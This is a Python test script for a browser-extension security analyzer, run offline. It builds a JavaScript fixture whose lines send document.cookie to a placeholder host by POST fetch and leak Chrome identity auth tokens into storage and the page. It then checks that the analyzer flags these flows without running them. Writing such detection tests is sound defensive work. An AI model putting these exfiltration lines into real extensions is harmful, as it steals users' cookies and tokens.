"""Universal source plans plus real native controls, entirely offline."""
import json
from pathlib import Path
import shutil
import subprocess
import sys
import tempfile

ROOT=Path(__file__).resolve().parents[1]
sys.path.insert(0,str(ROOT/'tools'))
from linux_chrome_probe import run,FIXTURE

def main():
    with tempfile.TemporaryDirectory(prefix='crx-owasp-controls-')as temporary:
        folder=Path(temporary)/'fixture';shutil.copytree(FIXTURE,folder)
        # This module is parsed as test evidence, never loaded by the fixture.
        source="""'use strict';
const copied=document.cookie;
fetch('https://fixture.invalid/',{method:'POST',body:JSON.stringify({copied:fixtureBranch?copied:'public'})});
chrome.storage.local.set({['privateValue']:`${copied}:tail`});
chrome.cookies.get({},renamed=>chrome.storage.sync.set({saved:renamed.value}));
chrome.identity.getAuthToken({},renamed=>chrome.storage.session.set({saved:renamed}));
localStorage.setItem('private',copied);
chrome.identity.getAuthToken({},secret=>chrome.scripting.executeScript({world:'MAIN',func:forwarded=>{
 document.body.textContent=forwarded;
 document.querySelector('input').value=forwarded;
 window.postMessage(forwarded,'*');
 window.unusualPrivateValue=forwarded;
 JSON.stringify(forwarded);
},args:[secret]}));
fetch('https://fixture.invalid/',{method:'POST',body:unknownEncoder(document.cookie)});
const publicSetting='dark';chrome.storage.local.set({theme:publicSetting});
"""
        filename='renamed-flow-evidence.js';(folder/filename).write_text(source)
        helper=ROOT/'target/debug/examples/owasp_fixture_plan';assert helper.is_file(),'Build the trusted fixture-plan example first'
        plan=json.loads(subprocess.check_output([str(helper),str(folder/filename)]))
        assert {c['rule_id']for c in plan['checks']}=={'sensitive_network','sensitive_storage','sensitive_dom','sensitive_page_objects'}
        assert any(c['validation']['recipe']['gaps']for c in plan['checks'])
        # A wrong hash and an invalid source span must both fail before a replay.
        tampered=json.loads(json.dumps(plan['checks'][0]));tampered['evidence']['column']+=500;tampered['validation']['analyzed_text_sha256']='0'*64
        invalid=json.loads(json.dumps(plan['checks'][0]));invalid['evidence']['column']+=600;invalid['validation']['recipe']['value']['range']=[0,len(source.encode())+1]
        plan['checks'].extend([tampered,invalid]);(folder/'validator-fixture-plan.json').write_text(json.dumps(plan))
        result=run(None,None,fixture_path=folder,perform_comparison=False)
        records=result['security_validation']['checks']
        # Keys include the actual source line; avoid assumptions about minifying.
        by_key={r['check_key']:r for r in records}
        def record(c):return by_key[f"{c['rule_id']}:{filename}:{c['evidence']['line']}:{c['evidence']['column']}"]
        tested=[];unavailable=[]
        for check in plan['checks'][:-2]:
            rec=record(check)
            if check['validation']['recipe']['gaps']:
                assert rec['executed']is False and 'remains open'in rec['reason'],rec;unavailable.append(rec);continue
            assert rec['status']=='validated_control',rec
            actual=rec['actual'];assert actual['synthetic_canary']and actual['source_hash_verified']and actual['code_evaluated']is False,rec
            assert actual['positive_control']and actual['negative_control'],rec
            assert actual['marker_preserved'],rec
            if check['rule_id']=='sensitive_network':
                assert actual['possible_value_cases']==2 and actual['original_branch_selected']is False,rec
                assert sorted(c['marker_preserved']for c in actual['cases'])==[False,True],rec
            assert actual['original_call_executed']is False and actual['caller_authorization_tested']is False,rec
            assert actual.get('network_attempted')is not True and actual.get('request_sent')is not True,rec
            if actual['primitive']=='storage_write_read_remove':assert actual['cleanup_verified']and actual['original_keys_changed']is False,rec
            tested.append(rec)
        assert record(tampered)['executed']is False and 'hash mismatch'in record(tampered)['reason']
        assert record(invalid)['executed']is False and 'bounded'in record(invalid)['reason']
        assert result['network_interfaces']==['lo']and not result['network_probe']['connected']
        evidence={'passed':True,'rules':sorted({r['rule_id']for r in tested}),'tested':len(tested),'unavailable':len(unavailable),'wrong_hash_rejected':True,'wrong_span_rejected':True,'unknown_transform_not_cleared':True,'original_code_executed':False,'network_disabled':True,'checks':records,'coverage':plan['data_flow_coverage']}
        (ROOT/'benchmarks/owasp-dataflow-linux-2026-12-23.json').write_text(json.dumps(evidence,indent=2)+'\n')
        print(json.dumps({k:v for k,v in evidence.items()if k not in('checks','coverage')}))

if __name__=='__main__':main()
